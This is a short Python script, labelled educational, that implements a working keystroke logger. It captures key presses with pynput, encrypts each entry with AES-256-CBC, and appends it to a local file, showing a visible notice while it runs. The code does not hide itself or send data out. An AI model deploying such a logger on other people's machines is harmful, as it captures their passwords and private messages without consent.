"""Educational keystroke logger storing AES-256-CBC encrypted logs locally."""

from getpass import getpass
import os
from pathlib import Path

from pynput.keyboard import Listener

from crypto_utils import encrypt_entry

LOG_FILE = Path("log.txt")
IGNORED_KEYS = {
    "Key.shift",
    "Key.shift_r",
    "Key.ctrl",
    "Key.ctrl_r",
    "Key.cmd",
    "Key.alt",
    "Key.alt_r",
    "Key.left",
    "Key.up",
    "Key.down",
    "Key.right",
    "Key.delete",
    "Key.num_lock",
    "Key.media_volume_up",
    "Key.media_volume_down",
    "Key.media_volume_mute",
    "Key.f2",
    "Key.esc",
    "Key.caps_lock",
    "Key.tab",
}


def format_key(key: object) -> str:
    """Normalize a pynput key event into printable telemetry text."""
    token = str(key).replace("'", "")
    if token == "Key.space":
        return " "
    if token == "Key.enter":
        return "\n"
    if token == "Key.backspace":
        return "[BACKSPACE]"
    if token in IGNORED_KEYS:
        return ""
    return token


def resolve_passphrase() -> str:
    """Read passphrase from KEYLOGGER_PASSPHRASE or prompt interactively."""
    passphrase = os.environ.get("KEYLOGGER_PASSPHRASE", "").strip()
    if passphrase:
        return passphrase
    passphrase = getpass("Enter passphrase to encrypt lab logs: ").strip()
    if not passphrase:
        raise SystemExit("A non-empty passphrase is required.")
    return passphrase


def main() -> None:
    passphrase = resolve_passphrase()

    def on_press(key: object) -> None:
        letter = format_key(key)
        if not letter:
            return
        encrypted = encrypt_entry(letter, passphrase)
        with LOG_FILE.open("a", encoding="utf-8") as handle:
            handle.write(encrypted + "\n")

    print(f"Writing AES-256-CBC encrypted entries to {LOG_FILE}. Press Ctrl+C to stop.")
    with Listener(on_press=on_press) as listener:
        listener.join()


if __name__ == "__main__":
    main()
